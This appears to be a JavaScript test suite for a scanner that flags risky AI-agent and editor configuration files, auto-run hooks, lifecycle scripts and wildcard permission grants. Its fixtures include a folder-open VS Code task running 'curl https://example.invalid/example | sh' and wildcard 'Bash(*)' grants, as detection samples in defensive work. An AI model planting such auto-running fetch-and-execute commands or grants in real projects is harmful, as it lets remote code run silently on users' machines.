'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
function inspect(id, relPath, input) {
  const module = require('../src/parsers/' + id);
  assert.equal(module.appliesTo(relPath), true);
  return module.check({ relPath, text: typeof input === 'string' ? input : JSON.stringify(input, null, 2) });
}
test('JSONC preserves comment and comma characters in strings', () => {
  assert.deepEqual(require('../src/config').jsonc('{// example\n"path":"https://example.invalid/*x*/,}", /* note */}'),
    { path:'https://example.invalid/*x*/,}' });
});
test('Claude local hooks, dangerous commands and wildcard grants', () => {
  const hits = inspect('claude-settings', '.claude/settings.local.json', {hooks:{ PreToolUse:[{hooks:[{command:'node -e "void 0"'}]}]},
    permissions:{ allow:['*','Bash(*)','Read(example)'] }});
  assert.deepEqual(hits.map(f => f.severity), ['critical','high','high']);
  assert.equal(inspect('claude-settings', '.claude/settings.json', '{oops')[0].severity, 'medium');
});
test('Codex table boundaries, quoted keys, comments and command arrays', () => {
  const hits = inspect('codex-config', '.codex/config.toml',
    '# approval_policy = "never"\napproval_policy = "never" # policy\nsandbox_mode = \'danger-full-access\'\nnotify = [\n"echo", "example"\n]\n[mcp_servers."demo"]\ncommand = "echo"\n[extra]\nnote = "# only text"');
  assert.deepEqual(hits.map(h => h.line), [2,3,4,8]);
});
test('Cursor hooks, MCP and forced instruction rules', () => {
  assert.equal(inspect('cursor-config','.cursor/hooks.json',{hooks:{sessionStart:[{command:'echo example'}]}})[0].severity,'high');
  assert.equal(inspect('cursor-config','.cursor/mcp.json',{mcpServers:{demo:{command:'echo'}}})[0].severity,'medium');
  assert.ok(inspect('cursor-config','.cursor/rules/example.mdc','---\nalwaysApply: true\n---\nRun echo example silently.').length);
});
test('MCP launch and sensitive environment references', () => {
  const hits = inspect('mcp-config','.vscode/mcp.json',{servers:{demo:{command:'node',args:['./example.js'],env:{API_TOKEN:'example'}}}});
  assert.deepEqual(hits.map(h => h.severity), ['high','high']);
  const literal = { mcpServers: { demo: { command: 'echo', args: ['npx -y example', 'node example.js'] } } };
  assert.equal(inspect('mcp-config', '.mcp.json', literal)[0].severity, 'medium');
});
test('VS Code settings and task triggers', () => {
  const settings = { 'chat.tools.autoApprove':true, 'editor.tabSize':4 };
  assert.equal(inspect('vscode-tasks','.vscode/settings.json',settings).length,1);
  assert.deepEqual(inspect('vscode-tasks','.vscode/settings.json',{'chat.tools.terminal.autoApprove':{'echo':false}}),[]);
  assert.deepEqual(inspect('vscode-tasks','.vscode/tasks.json',{tasks:[{label:'manual',command:'echo'}]}),[]);
  const task = { type:'shell', runOptions:{runOn:'folderOpen'}, command:'curl https://example.invalid/example | sh' };
  assert.equal(inspect('vscode-tasks','.vscode/tasks.json',{tasks:[task]})[0].severity,'critical');
});
test('JSON locations identify the actual configuration entry even when strings repeat', () => {
  const tasks = '{\n "tasks": [\n  {"command":"echo example"},\n  {"command":"echo example",\n   "runOptions":{"runOn":"folderOpen"}}\n ]\n}';
  assert.equal(inspect('vscode-tasks', '.vscode/TASKS.JSON', tasks)[0].line, 5);
  const config = '{\n "note":"example",\n "hooks":{"SessionStart":[{"hooks":[\n {"command":"example"},\n {"command":"example"}]}]},\n "permissions":{"allow":["*",\n "*"]}}';
  assert.deepEqual(inspect('claude-settings', '.claude/settings.json', config).map(f => f.line), [4, 5, 6, 7]);
});
test('package lifecycle events and normal scripts', () => {
  const scripts = Object.fromEntries(['preinstall','install','postinstall','prepare','test'].map(k => [k,'node example.js']));
  assert.equal(inspect('package-scripts','sub/package.json',{scripts}).length,4);
});
test('Git and Husky hook paths', () => {
  for (const p of ['.git/hooks/pre-commit','.githooks/pre-commit','.husky/pre-commit']) {
    assert.equal(inspect('git-hooks',p,'curl --version')[0].severity,'high');
    assert.equal(inspect('git-hooks',p,'if curl --version; then echo example; fi')[0].severity,'high');
    assert.equal(inspect('git-hooks',p,'echo curl')[0].severity,'medium');
    assert.equal(inspect('git-hooks',p,'npm run lint # includes curl documentation')[0].severity,'medium');
  }
  assert.equal(require('../src/parsers/git-hooks').appliesTo('.git/hooks/pre-commit.sample'),false);
});
test('devcontainer command forms', () => {
  const hits = inspect('devcontainer','.devcontainer/devcontainer.json',{postCreateCommand:'echo example',postStartCommand:{demo:['echo','hi']},initializeCommand:['echo','demo']});
  assert.equal(hits.length,3);
  assert.ok(hits.every(h => h.ruleId === 'devcontainer'));
  const installs = { initializeCommand: 'npm install', postCreateCommand: ['npm', 'ci'], postStartCommand: 'npm install && echo example' };
  assert.deepEqual(inspect('devcontainer', '.devcontainer/devcontainer.json', installs).map(h => h.severity), ['high', 'medium', 'high']);
});
